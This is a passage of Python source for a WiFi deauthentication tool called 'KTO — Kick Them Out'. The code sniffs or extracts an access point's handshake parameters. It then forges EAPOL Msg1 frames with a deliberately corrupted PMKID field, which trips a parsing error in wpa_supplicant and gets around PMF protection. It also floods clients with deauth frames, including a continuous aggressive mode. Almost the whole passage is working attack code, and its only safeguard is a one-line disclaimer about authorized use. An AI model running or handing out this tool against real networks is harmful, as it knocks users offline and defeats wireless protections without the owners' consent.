                    ["wpa_supplicant", "-i", managed_iface, "-c", wpa_conf_path,
                     "-f", wpas_log, "-dd"],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                )

                associated = False
                info("Waiting for association (up to 20 s)…")
                for tick in range(40):
                    time.sleep(0.5)
                    try:
                        lnk = subprocess.run(
                            ["iw", "dev", managed_iface, "link"],
                            capture_output=True, text=True, timeout=2,
                        ).stdout
                        if self.target_bssid.replace(":", "").lower() in lnk.replace(":", "").lower():
                            associated = True
                            break
                    except Exception:
                        pass
                    if tick % 8 == 7:
                        info(f"Still waiting… ({(tick+1)//2} s)")

                if associated:
                    good("Associated ✓ — waiting for AP Msg1…")
                    deadline = time.monotonic() + 8
                    while time.monotonic() < deadline and self.ap_key_info is None:
                        time.sleep(0.4)
                        self._parse_ap_handshake_params(wpas_log)
                else:
                    warn("Association timed out — scanning log anyway…")
                    self._parse_ap_handshake_params(wpas_log)

                if self.ap_key_info is not None:
                    good(f"EAPOL Msg1 captured! Key Info=0x{self.ap_key_info:04x}, Replay CTR={self.ap_replay_ctr}")
                    success = True
                    break

                warn(f"Attempt {attempt} failed — Msg1 not found.")
                if wpas_proc:
                    try:   wpas_proc.terminate(); wpas_proc.wait(timeout=3)
                    except Exception: wpas_proc.kill()
                    wpas_proc = None
                subprocess.run(
                    ["pkill", "-f", f"wpa_supplicant.*[- ]{managed_iface}([^a-z0-9]|$)"],
                    capture_output=True, check=False,
                )
                time.sleep(1.0)

        except Exception as e:
            bad(f"Wrong‑pass EAPOL: exception: {e}")
        finally:
            if wpas_proc:
                try:   wpas_proc.terminate(); wpas_proc.wait(timeout=3)
                except Exception: wpas_proc.kill()
            subprocess.run(
                ["pkill", "-f", f"wpa_supplicant.*[- ]{managed_iface}([^a-z0-9]|$)"],
                capture_output=True, check=False,
            )
            if wpa_conf_path:
                try:   os.unlink(wpa_conf_path)
                except Exception: pass

        self._restore_monitor_after_pmf(managed_iface, managed_via)
        return success

    def _parse_ap_handshake_params(self, log_path: str):
        """
        Read Key Info and replay counter from the AP's Msg1 in the
        wpa_supplicant log.  These are used to build fake EAPOL Msg1
        frames — nothing is hardcoded, we use what the real AP sent.
        """
        try:
            lines = open(log_path, errors="replace").readlines()
        except Exception:
            return

        for ln in lines:
            if "RX EAPOL-Key" not in ln or "hexdump" not in ln:
                continue
            m = re.search(r"hexdump\(len=\d+\):\s*((?:[0-9a-f]{2}\s*)+)", ln, re.I)
            if not m:
                continue
            try:
                raw = bytes.fromhex(m.group(1).replace(" ", ""))
            except ValueError:
                continue
            if len(raw) < 17:
                continue

            # raw[0:4] = EAPOL version, type, length (big-endian)
            # raw[4]   = Key Descriptor Type
            # raw[5:7] = Key Info
            # raw[7:9] = Key Length
            # raw[9:17]= Replay Counter
            key_info       = struct.unpack(">H", raw[5:7])[0]
            replay_counter = struct.unpack(">Q", raw[9:17])[0]

            # Msg1 from AP: KeyACK=1 (bit7), KeyMIC=0 (bit8)
            key_ack = (key_info >> 7) & 1
            key_mic = (key_info >> 8) & 1
            if key_ack and not key_mic:
                self.ap_key_info   = key_info
                self.ap_replay_ctr = replay_counter
                return   # first Msg1 is enough

    def _build_fake_msg1(self, client: str):
        """
        Build a fake 4-Way Handshake Msg1 targeting a specific client.
        EAPOL frames are DATA frames, not protected by PMF.
        A corrupted PMKID KDE triggers a parsing error in wpa_supplicant.
        """
        try:
            from scapy.layers.l2 import LLC, SNAP
        except ImportError:
            from scapy.all import LLC, SNAP

        key_info   = self.ap_key_info if self.ap_key_info is not None else 0x008a
        replay_ctr = self.ap_replay_ctr + 0x100
        anonce     = os.urandom(32)

        body  = struct.pack(">B",  2)           # Key Descriptor Type: IEEE 802.11
        body += struct.pack(">H",  key_info)    # Key Info (from AP's actual Msg1)
        body += struct.pack(">H",  16)          # Key Length (AES-128 = 16)
        body += struct.pack(">Q",  replay_ctr)  # Replay Counter (ahead of AP's last)
        body += anonce                           # ANonce (random 32 bytes)
        body += b"\x00" * 16                   # Key IV
        body += b"\x00" * 8                    # Key RSC
        body += b"\x00" * 8                    # Reserved
        body += b"\x00" * 16                   # Key MIC (zero for Msg1)

        # PMKID KDE: tag=0xDD, length=0xFF (CORRUPTED, should be 0x14).
        key_data  = bytes([0xdd, 0xff, 0x00, 0x0f, 0xac, 0x04]) + b"\x00" * 16
        body     += struct.pack(">H", len(key_data)) + key_data

        eapol = bytes([0x02, 0x03]) + struct.pack(">H", len(body)) + body

        pkt = (
            RadioTap() /
            Dot11(
                type=2, subtype=0,
                FCfield=0x02,
                addr1=client,
                addr2=self.target_bssid,
                addr3=self.target_bssid,
            ) /
            LLC(dsap=0xaa, ssap=0xaa, ctrl=3) /
            SNAP(OUI=0x0, code=0x888e) /
            Raw(load=eapol)
        )
        return pkt

    def _restore_monitor_after_pmf(self, managed_iface: str, managed_via: str):
        mon_iface = self.interface
        try:
            if managed_via == "vif_add":
                info(f"Removing temporary managed VIF {managed_iface}…")
                subprocess.run(["iw", "dev", managed_iface, "del"],
                               capture_output=True, check=False, timeout=6)
                good(f"{managed_iface} removed; {mon_iface} monitor unchanged ✓")

            elif managed_via == "base_iface":
                info(f"Restoring monitor VIF {mon_iface}…")
                phy_r = _get_phy_for_iface(managed_iface)
                subprocess.run(["iw", "dev", managed_iface, "del"],
                               capture_output=True, check=False, timeout=6)
                time.sleep(0.3)
                if phy_r:
                    subprocess.run(["iw", "dev", mon_iface, "del"],
                                   capture_output=True, check=False, timeout=4)
                    subprocess.run(["iw", "phy", phy_r, "interface", "add",
                                    mon_iface, "type", "monitor"],
                                   capture_output=True, check=False, timeout=6)
                    subprocess.run(["ip", "link", "set", mon_iface, "up"],
                                   capture_output=True, check=False, timeout=4)
                    self.interface = mon_iface
                    conf.iface     = mon_iface
                    good(f"Monitor VIF {mon_iface} restored ✓")
                else:
                    warn(f"Could not resolve phy — {mon_iface} may need manual restore")

            elif managed_via == "type_flip":
                info(f"Restoring {mon_iface} to monitor mode…")
                try:
                    subprocess.run(["ip", "link", "set", mon_iface, "down"],
                                   capture_output=True, timeout=4)
                    time.sleep(0.2)
                    r = subprocess.run(["iw", mon_iface, "set", "monitor", "control"],
                                       capture_output=True, text=True, timeout=4)
                    if r.returncode != 0:
                        subprocess.run(["iw", mon_iface, "set", "type", "monitor"],
                                       capture_output=True, timeout=4)
                    subprocess.run(["ip", "link", "set", mon_iface, "up"],
                                   capture_output=True, timeout=6)
                except subprocess.TimeoutExpired:
                    warn(f"Monitor restore timed out on {mon_iface} — driver may need reset.")
                    return
                time.sleep(0.4)
                chk = subprocess.run(["iw", "dev", mon_iface, "info"],
                                     capture_output=True, text=True, timeout=3).stdout
                if "type monitor" in chk:
                    conf.iface = mon_iface
                    good(f"{mon_iface} restored to monitor ✓")
                else:
                    warn(f"Monitor restore uncertain for {mon_iface} — verify manually")

        except Exception as e:
            bad(f"Monitor restore failed: {e}")

    def _sniff_eapol_passively(self):
        """
        Passive mode: sniff EAPOL Msg1 from the AP without connecting.
        Waits for a natural reconnect; sets self.ap_key_info when armed.
        """
        if not self.target_bssid:
            return

        bssid_target = self.target_bssid.upper()
        info(f"Passive EAPOL sniff: listening for Msg1 from {bssid_target} — waiting for a natural reconnect…")

        def _handle(pkt):
            if not self._running.is_set():
                return True
            if not pkt.haslayer(Dot11) or not pkt.haslayer(EAPOL):
                return False
            src = pkt[Dot11].addr2
            if not src or src.upper() != bssid_target:
                return False
            raw = bytes(pkt[EAPOL])
            if len(raw) < 17 or raw[1] != 3:
                return False
            key_body = raw[4:]
            if len(key_body) < 13:
                return False
            try:
                key_info   = struct.unpack(">H", key_body[1:3])[0]
                replay_ctr = struct.unpack(">Q", key_body[5:13])[0]
            except struct.error:
                return False
            if not ((key_info >> 7) & 1) or ((key_info >> 8) & 1):
                return False
            self.ap_key_info   = key_info
            self.ap_replay_ctr = replay_ctr
            dst = pkt[Dot11].addr1 or "??"
            good(f"Passive EAPOL: Msg1 captured  AP → {dst}")
            good(f"  Key Info = 0x{key_info:04x}   Replay CTR = {replay_ctr}")
            good("  Armed — fake Msg1 will now fire on every discovered client.")
            return True

        while self._running.is_set() and self.ap_key_info is None:
            try:
                sniff(
                    iface=self.interface,
                    lfilter=lambda p: p.haslayer(EAPOL),
                    stop_filter=_handle,
                    timeout=4,
                    store=False,
                )
            except Exception as e:
                if self._running.is_set():
                    warn(f"Passive EAPOL sniff error: {e}")
                break

    # ── Packet construction ──────────────────────────────────────────────────

    def _build_deauth(self, dst: str, src: str):
        """
        Proper 802.11 management frame.
          addr1 = DA  (receiver)
          addr2 = SA  (transmitter)
          addr3 = BSSID  ← always the AP MAC, regardless of direction
        """
        return (
            RadioTap()
            / Dot11(
                type=0, subtype=12,
                addr1=dst,
                addr2=src,
                addr3=self.target_bssid,
            )
            # configurable reason code via self.reason
            / Dot11Deauth(reason=self.reason)
        )

    def _deauth_scapy(self, client: str):
        bssid = self.target_bssid
        kw    = dict(iface=self.interface, verbose=False)

        if self.ap_key_info is not None:
            # PMF bypass: send fake EAPOL Msg1 instead of deauth frames
            try:
                msg1 = self._build_fake_msg1(client)
                if msg1:
                    sendp(msg1, count=self.deauth_count, inter=0.05, **kw)
            except Exception as e:
                warn(f"  PMF bypass (fake Msg1) error: {e}")
        else:
            # Normal deauth (AP → Client, Client → AP)
            sendp(self._build_deauth(dst=client, src=bssid),
                  count=self.deauth_count, inter=0.05, **kw)
            sendp(self._build_deauth(dst=bssid,  src=client),
                  count=self.deauth_count, inter=0.05, **kw)

            if self.broadcast:
                sendp(self._build_deauth(dst="ff:ff:ff:ff:ff:ff", src=bssid),
                      count=self.deauth_count, inter=0.05, **kw)

    def _deauth_aireplay(self, client: str):
        if self.ap_key_info is not None:
            self._deauth_scapy(client)   # aireplay can't send fake Msg1
        else:
            subprocess.run(
                ["aireplay-ng", "--deauth", str(self.deauth_count),
                 "-a", self.target_bssid, "-c", client, self.interface],
                capture_output=True,
            )

    def _deauth(self, client: str):
        # Passive mode: stay silent until EAPOL sniff arms ap_key_info.
        if self.passive_bypass and self.ap_key_info is None:
            return
        try:
            if self.use_aireplay and self.ap_key_info is None:
                self._deauth_aireplay(client)
            else:
                self._deauth_scapy(client)
            # (cont.): increment stats under lock
            with self._stats_lock:
                self._stats[client] += 1
                burst_n = self._stats[client]
            kick(
                f"Kicked {C.BOLD}{client}{C.RESET}{vendor_tag(client)}"
                f"  (burst #{burst_n})"
            )
            # write to log file if --log was given
            if self._log_fh:
                vendor = oui_vendor(client) or "unknown"
                self._log_fh.write(
                    f"{datetime.now().strftime('%H:%M:%S')}  {client}  {vendor:<14}  burst #{burst_n}\n"
                )
                self._log_fh.flush()
        except Exception as e:
            bad(f"Deauth error ({client}): {e}")

    # ── Scan thread ──────────────────────────────────────────────────────────

    def _scan_loop(self):
        sweep = 0
        while self._running.is_set():
            sweep += 1
            info(f"Sweep #{sweep}  —  scanning…")
            found = self._scan_clients_once()

            # bail early if stopped during the scan window
            if not self._running.is_set():
                break

            with self._clients_lock:
                new_ones = found - self._seen
                gone     = self._clients - found
                self._clients = found

            for mac in new_ones:
                self._seen.add(mac)
                tag = vendor_tag(mac)
                if mac in self.whitelist:
                    warn(f"Whitelisted : {mac}{tag}")
                else:
                    info(f"New client  : {C.BOLD}{mac}{C.RESET}{tag}")

            for mac in gone:
                if mac not in self.whitelist:
                    info(f"Left        : {C.DIM}{mac}{C.RESET}{vendor_tag(mac)}")

            if not found:
                warn("No clients found this sweep.")
            else:
                info(f"Active clients: {len(found)}")

            # In non-aggressive mode, deauth happens here sequentially
            if not self.aggressive and not self.scan_only:
                with self._clients_lock:
                    targets = set(self._clients)
                for mac in targets:
                    if mac not in self.whitelist and self._running.is_set():
                        self._deauth(mac)

            # Interruptible sleep before next sweep
            deadline = time.monotonic() + self.interval
            while time.monotonic() < deadline and self._running.is_set():
                time.sleep(0.25)

    # ── Deauth thread (aggressive only) ──────────────────────────────────────

    def _deauth_loop(self):
        """Hammer known clients continuously, independent of scan timing."""
        while self._running.is_set():
            with self._clients_lock:
                targets = set(self._clients)

            if not targets:
                time.sleep(0.5)
                continue

            for mac in targets:
                if not self._running.is_set():
                    break
                if mac not in self.whitelist:
                    self._deauth(mac)
                    # configurable per-client delay prevents
                    # the loop from becoming a tight busy-spin when there
                    # are few clients and also gives the NIC breathing room
                    if self.deauth_delay > 0:
                        time.sleep(self.deauth_delay)

    # ── Live table ───────────────────────────────────────────────────────────

    def _table_loop(self):
        # refreshes every 2 s — only active when --live-table is set
        while self._running.is_set():
            time.sleep(2)
            with self._stats_lock:
                stats = dict(self._stats)
            if not stats:
                continue
            os.system("clear")
            if self.ap_key_info is not None:
                pmf_status = f"{C.CYAN}[PMF Bypass: Msg1 armed]{C.RESET}"
            elif self.passive_bypass:
                pmf_status = f"{C.YELLOW}[PMF Passive: waiting for Msg1…]{C.RESET}"
            else:
                pmf_status = ""
            print(f"\n{C.BOLD}{C.RED}  KTO — {self.ssid}{C.RESET}  {C.DIM}{datetime.now().strftime('%H:%M:%S')}{C.RESET}  {pmf_status}\n")
            print(f"  {C.DIM}{'MAC':<20} {'Vendor':<16} {'Kicks':>5}{C.RESET}")
            print(f"  {C.DIM}{'─'*45}{C.RESET}")
            for mac, n in sorted(stats.items(), key=lambda x: -x[1]):
                vendor = oui_vendor(mac) or "—"
                print(f"  {C.BOLD}{mac:<20}{C.RESET} {C.DIM}{vendor:<16}{C.RESET} {C.RED}{n:>5}{C.RESET}")
            print()

    # ── Entry point ──────────────────────────────────────────────────────────

    def run(self):
        check_root()
        check_dependency("airodump-ng")
        if self.use_aireplay:
            check_dependency("aireplay-ng")
        if self.auto_monitor:
            check_dependency("airmon-ng")
            self._base_iface = self.interface          # save before rename
            self.interface   = enable_monitor_mode(self.interface)
            self._mon_created = True
            conf.iface       = self.interface

        # Add our own interface MAC to the whitelist so we never kick ourselves
        my_mac = get_iface_mac(self.interface)
        if my_mac:
            self.whitelist.add(my_mac)
            info(f"Self MAC {C.BOLD}{my_mac}{C.RESET} automatically whitelisted")

        art = (
            "⠀⠀⠀⢀⣤⣶⣿⣿⣿⣷⣶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⣶⣾⣿⣷⣶⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠹⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠈⠛⠿⣿⣿⣿⣿⠿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠀⣠⣤⣤⣤⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⣀⣤⣤⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠿⣿⣿⣿⣿⣿⠿⠋⠀⣚⣫⣭⣶⣮⡝⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⢀⣴⣿⣿⠿⠿⣿⣿⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⣭⣤⣶⣶⣿⣿⣿⣿⣿⣿⣿⠇⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⣰⣿⣿⡟⣱⣿⣿⣦⡙⣿⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣤⣶⣶⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⣛⣥⣾⣿⣿⣿⣿⣿⣷⡀⠀⠀⠀⠀\n"
            "⠀⣰⣿⣿⣿⣧⢻⣿⣿⣿⣿⣌⢿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠿⢛⣛⣭⣵⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣆⠀⠀⠀\n"
            "⢠⣿⣿⣿⣿⣿⣎⢿⣿⣿⣿⣿⣷⣥⣀⣀⣀⣀⣤⣤⣤⣤⡀⠀⠀⠀⠀⠀⠙⣛⣛⣛⣋⣭⣭⣥⣶⣶⡿⠿⠟⠛⠋⠉⠀⠙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⠀⠀\n"
            "⣼⣿⣿⣿⣿⣿⣿⣦⡙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡷⠀⠀⠀⠀⠀⠀⠉⠙⠛⠛⠉⠉⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⠀\n"
            "⣿⣿⣿⣿⠹⣿⣿⣿⣿⣶⣭⣙⡻⠿⠿⠿⠿⠿⠿⠿⠿⠛⠁⠀⠀⠀⠀⣀⣀⣤⣤⣴⣶⣶⣾⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡆\n"
            "⣿⣿⣿⣿⡀⢹⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⢀⣀⣤⣴⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⢈⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇\n"
            "⢹⣿⣿⣿⣧⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣄⣤⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁⠀⠀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇\n"
            "⠈⢿⣿⣿⣿⠆⠈⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⠛⠛⠛⠉⠉⠉⠉⠉⠀⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠃⠀\n"
            "⠀⠈⠛⠛⠋⠀⠀⠀⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠛⠋⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠉⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠻⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⠋⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣰⣿⣿⣿⣿⣿⣿⣿⣿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣰⣿⣿⣿⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣿⣿⣿⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢿⣿⣿⣿⣿⠟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⡏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
            "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⣿⡿⠟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"
        )
        print(f"\033[31m{art}{C.RESET}")
        print(f"\n{C.BOLD}{C.RED}  KTO — Kick Them Out  v{VERSION}{C.RESET}\n")
        info(f"Interface  : {self.interface}")
        info(f"Target SSID: {self.ssid}")
        if self.scan_only:
            info(f"Mode       : {C.YELLOW}SCAN ONLY{C.RESET} (passive, no deauth)")
        else:
            engine = "aireplay-ng" if self.use_aireplay else "scapy 802.11"
            agr    = f"  {C.YELLOW}[AGGRESSIVE — threaded]{C.RESET}" if self.aggressive else ""
            info(f"Deauth     : {engine}{agr}")
            info(f"Burst      : {self.deauth_count} frames / direction  (reason {self.reason})")
        if self.whitelist:
            info(f"Whitelist  : {', '.join(self.whitelist)}")
        info(f"Scan dur.  : {self.scan_duration} s   Sweep interval: {self.interval} s")
        if self._log_fh:
            info(f"Log file   : {self._log_fh.name}")
        print()

        if not self.find_target():
            self._cleanup()
            sys.exit(1)

        # PMF bypass for WPA2+PMF only
        if self.pmf_bypass:
            info("Attempting wrong‑password EAPOL extraction…")
            if self._perform_wrong_pass_eapol_extract():
                good("PMF bypass active — fake Msg1 will be used.")
            else:
                warn("Wrong‑password extraction failed. Falling back to passive sniff.")
                self.passive_bypass = True
                threading.Thread(
                    target=self._sniff_eapol_passively,
                    daemon=True,
                    name="eapol_sniff",
                ).start()

        if self.target_channel:
            set_channel(self.interface, self.target_channel)

        info("Running. Ctrl+C to stop.\n")

        scan_t = threading.Thread(target=self._scan_loop, daemon=True, name="scan")
        scan_t.start()

        if self.live_table:
            threading.Thread(target=self._table_loop, daemon=True, name="table").start()

        if self.aggressive and not self.scan_only:
            self._deauth_thread = threading.Thread(target=self._deauth_loop, daemon=True, name="deauth")
            self._deauth_thread.start()

        scan_t.join()


# ── CLI ─────────────────────────────────────────────────────────────────────

def load_whitelist(flag_value: str | None, file_path: str | None) -> set[str]:
    macs: set[str] = set()

    if flag_value:
        for raw in flag_value.split(","):
            mac = normalize_mac(raw.strip())
            if validate_mac(mac):
                macs.add(mac)
            elif raw.strip():
                warn(f"Invalid MAC in --whitelist (skipped): {raw.strip()}")

    if file_path:
        p = Path(file_path)
        if not p.exists():
            bad(f"Whitelist file not found: {file_path}")
            sys.exit(1)
        for line in p.read_text().splitlines():
            mac = normalize_mac(line.strip())
            if validate_mac(mac):
                macs.add(mac)
            elif line.strip() and not line.strip().startswith("#"):
                warn(f"Invalid line in whitelist file (skipped): {line.strip()}")

    return macs


def main():
    parser = argparse.ArgumentParser(
        description=f"KTO v{VERSION} — Kick Them Out: WiFi deauth tool for authorized pen-testing",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
examples:
  sudo python3 kto.py -i wlan0mon -t "CorpNet"
  sudo python3 kto.py -i wlan0    -t "CorpNet" --auto-monitor
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --aggressive
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --scan-only
  sudo python3 kto.py -i wlan0mon -t "CorpNet" -w AA:BB:CC:DD:EE:FF
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --whitelist-file safe.txt
  sudo python3 kto.py -i wlan0mon -t "CorpNet" -n 10 --aireplay --broadcast
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --scan-duration 12 --delay 0.2
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --auto-bssid   # mesh / multi-AP
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --reason 1     # 1=unspecified
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --log kicks.txt
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --live-table
  sudo python3 kto.py -i wlan0mon -t "CorpNet" --no-bypass    # disable PMF bypass

disclaimer:
  Only use on networks you own or have explicit written permission to test.
  Unauthorized deauthentication attacks are illegal in most jurisdictions.
        """,
    )

    parser.add_argument("-i", "--interface",    required=True,
                        help="Wireless interface (monitor mode, or combine with --auto-monitor)")
    parser.add_argument("-t", "--target",       required=True,
                        help="Target WiFi SSID")
    parser.add_argument("-w", "--whitelist",    default=None,
                        help="Comma-separated MACs to spare from deauth")
    parser.add_argument("--whitelist-file",     default=None, metavar="FILE",
                        help="File of MACs to spare, one per line (# = comment)")
    parser.add_argument("-c", "--channel",      type=int, default=None,
                        help="Force a specific channel (skips auto-detect)")
